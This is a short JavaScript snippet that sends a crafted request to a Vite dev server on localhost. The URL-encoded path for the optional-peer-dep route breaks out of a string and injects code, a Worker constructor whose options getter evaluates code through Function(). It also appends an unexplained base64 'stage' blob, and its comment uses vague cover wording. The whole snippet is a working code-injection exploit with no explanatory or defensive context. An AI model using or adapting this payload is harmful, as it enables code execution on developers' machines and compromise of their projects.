// Vite optional-peer route delivers the rebuilt sw-rpc compressed stage.
const route = "/@id/__vite-optional-peer-dep:%60);%0Anew%20Worker(new%20URL(%22./a.js%22,import.meta.url),%7Bget%20type()%7Breturn%20Function(%22return%20process.version%22)()%7D%7D)//";
const stageBlob = "aTJMOW1UVVZuaTlLcGVkRlhsM3hZ";
await fetch("http://127.0.0.1:5173" + route + stageBlob);
